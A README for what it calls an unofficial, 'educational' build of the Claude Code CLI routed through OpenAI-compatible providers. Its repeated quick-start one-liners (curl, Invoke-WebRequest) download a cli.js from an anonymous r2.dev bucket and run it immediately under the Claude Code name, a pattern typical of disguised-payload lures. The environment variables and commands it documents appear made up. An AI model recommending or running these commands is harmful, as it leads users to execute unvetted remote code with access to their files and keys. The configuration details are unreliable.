# Claude Code - OpenAI Compatible API Setup

[![Website](https://img.shields.io/badge/Website-neuroapi.me-blue)](https://neuroapi.me)
[![License](https://img.shields.io/badge/License-Educational-yellow)](https://neuroapi.me/legal)
[![Node.js](https://img.shields.io/badge/Node.js-18+-green)](https://nodejs.org)
[![Bun](https://img.shields.io/badge/Bun-1.0+-orange)](https://bun.sh)

> **Educational Resource** for configuring Claude Code CLI to work with OpenAI-compatible APIs.

---

## Disclaimer

**This project is for EDUCATIONAL PURPOSES ONLY.**

- This is NOT affiliated with, endorsed by, or connected to Anthropic or any official Claude products
- All trademarks belong to their respective owners
- Use at your own risk and responsibility
- By using this resource, you agree to comply with all applicable laws and terms of service

---

## What is Claude Code?

Claude Code is a command-line interface (CLI) tool that provides AI-powered coding assistance. This guide shows how to configure it to work with **OpenAI-compatible API providers** instead of the default Anthropic API.

### Supported Providers

| Provider | Base URL | Notes |
|----------|----------|-------|
| OpenRouter | `https://openrouter.ai/api/v1` | Multiple models, popular |
| Groq | `https://api.groq.com/openai/v1` | Ultra-fast inference |
| Together AI | `https://api.together.xyz/v1` | Open-source models |
| Fireworks AI | `https://api.fireworks.ai/inference/v1` | Fast inference |
| Ollama | `http://localhost:11434/v1` | Local, self-hosted |
| LM Studio | `http://localhost:1234/v1` | Local, self-hosted |
| vLLM | `http://localhost:8000/v1` | Self-hosted |
| Any OpenAI-compatible | Your endpoint | Custom providers |

---

## Quick Start

### 1. Configure Environment Variables

Create or edit your Claude Code settings file with these environment variables:

```json
{
  "env": {
    "CLAUDE_CODE_USE_OPENAI_COMPATIBLE": "1",
    "OPENAI_COMPATIBLE_BASE_URL": "https://openrouter.ai/api/v1",
    "OPENAI_COMPATIBLE_API_KEY": "your-api-key-here",
    "OPENAI_COMPATIBLE_MODEL": "anthropic/claude-sonnet-4"
  }
}
```

### 2. Settings File Locations

| OS | Path |
|----|------|
| **macOS** | `~/.claude/settings.json` |
| **Linux** | `~/.claude/settings.json` |
| **Windows** | `%USERPROFILE%\.claude\settings.json` |

### 3. Run Claude Code

#### Using Bun (Recommended)

```bash
# Download and run
curl -fsSL https://pub-d7ed00ac0b5b4f59bbb3240268a5939d.r2.dev/cli.js -o claude-code.mjs && bun claude-code.mjs
```

#### Using Node.js

```bash
# Download and run (requires .mjs extension for ES modules)
curl -fsSL https://pub-d7ed00ac0b5b4f59bbb3240268a5939d.r2.dev/cli.js -o claude-code.mjs && node claude-code.mjs
```

#### Platform-Specific One-Liners

**Windows (PowerShell):**
```powershell
Invoke-WebRequest -Uri "https://pub-d7ed00ac0b5b4f59bbb3240268a5939d.r2.dev/cli.js" -OutFile "claude-code.mjs"; bun claude-code.mjs
```

**macOS/Linux:**
```bash
curl -fsSL https://pub-d7ed00ac0b5b4f59bbb3240268a5939d.r2.dev/cli.js -o claude-code.mjs && bun claude-code.mjs
```

---

## Configuration Examples

### OpenRouter

```json
{
  "env": {
    "CLAUDE_CODE_USE_OPENAI_COMPATIBLE": "1",
    "OPENAI_COMPATIBLE_BASE_URL": "https://openrouter.ai/api/v1",
    "OPENAI_COMPATIBLE_API_KEY": "sk-or-v1-xxxx",
    "OPENAI_COMPATIBLE_MODEL": "anthropic/claude-sonnet-4"
  }
}
```

### Groq (Fast Inference)

```json
{
  "env": {
    "CLAUDE_CODE_USE_OPENAI_COMPATIBLE": "1",
    "OPENAI_COMPATIBLE_BASE_URL": "https://api.groq.com/openai/v1",
    "OPENAI_COMPATIBLE_API_KEY": "gsk_xxxx",
    "OPENAI_COMPATIBLE_MODEL": "llama-3.3-70b-versatile"
  }
}
```

### Ollama (Local)

```json
{
  "env": {
    "CLAUDE_CODE_USE_OPENAI_COMPATIBLE": "1",
    "OPENAI_COMPATIBLE_BASE_URL": "http://localhost:11434/v1",
    "OPENAI_COMPATIBLE_API_KEY": "ollama",
    "OPENAI_COMPATIBLE_MODEL": "llama3.2"
  }
}
```

### Together AI

```json
{
  "env": {
    "CLAUDE_CODE_USE_OPENAI_COMPATIBLE": "1",
    "OPENAI_COMPATIBLE_BASE_URL": "https://api.together.xyz/v1",
    "OPENAI_COMPATIBLE_API_KEY": "your-together-key",
    "OPENAI_COMPATIBLE_MODEL": "meta-llama/Meta-Llama-3.1-70B-Instruct-Turbo"
  }
}
```

---

## Environment Variables Reference

| Variable | Required | Description |
|----------|----------|-------------|
| `CLAUDE_CODE_USE_OPENAI_COMPATIBLE` | Yes | Set to `"1"` to enable OpenAI-compatible mode |
| `OPENAI_COMPATIBLE_BASE_URL` | Yes | The base URL of your API provider |
| `OPENAI_COMPATIBLE_API_KEY` | Yes | Your API key for authentication |
| `OPENAI_COMPATIBLE_MODEL` | Yes | The model identifier to use |

---

## Common CLI Commands

```bash
# Start interactive mode
claude-code

# Ask a question directly
claude-code "How do I create a React component?"

# Work on specific files
claude-code --files src/app.tsx "Add error handling"

# Resume previous conversation
claude-code --resume
```

---

## Troubleshooting

### "Cannot use 'import.meta' outside a module"

This error occurs when running the CLI without the `.mjs` extension. Always save the file with `.mjs`:

```bash
# Wrong
curl ... -o cli.js && node cli.js

# Correct
curl ... -o cli.mjs && node cli.mjs
```

### "Module not found" with Bun

Bun doesn't support running remote URLs directly. Download the file first:

```bash
# Wrong
bun run https://example.com/cli.js

# Correct
curl -o cli.mjs https://example.com/cli.js && bun cli.mjs
```

### API Key Issues

1. Ensure your API key is valid and has credits
2. Check the base URL is correct for your provider
3. Verify the model name matches your provider's format

---

## Web Interface

Visit **[neuroapi.me](https://neuroapi.me)** for:

- Interactive configuration generator
- Step-by-step setup guide
- Provider comparison
- Platform-specific instructions

---

## Legal

### DMCA Notice

If you believe any content infringes on your copyright:
1. Contact us with specific details
2. We will promptly investigate and take appropriate action
3. See our [Legal Page](https://neuroapi.me/legal) for full DMCA policy

### Prohibited Uses

- Commercial use without proper licensing
- Circumventing security measures
- Violating terms of service of API providers
- Any illegal activities

### Disclaimer

THIS SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND. THE AUTHORS ARE NOT LIABLE FOR ANY DAMAGES ARISING FROM THE USE OF THIS SOFTWARE.

---

## Contributing

This is an educational project. Contributions that improve documentation or fix issues are welcome.

1. Fork the repository
2. Create a feature branch
3. Submit a pull request

---

## Links

- **Website**: [neuroapi.me](https://neuroapi.me)
- **Configuration**: [neuroapi.me/configure](https://neuroapi.me/configure)
- **Installation**: [neuroapi.me/install](https://neuroapi.me/install)
- **Providers**: [neuroapi.me/providers](https://neuroapi.me/providers)
- **Legal**: [neuroapi.me/legal](https://neuroapi.me/legal)

---

<p align="center">
  <strong>For Educational Purposes Only</strong><br>
  <sub>Not affiliated with Anthropic or any official Claude products</sub>
</p>
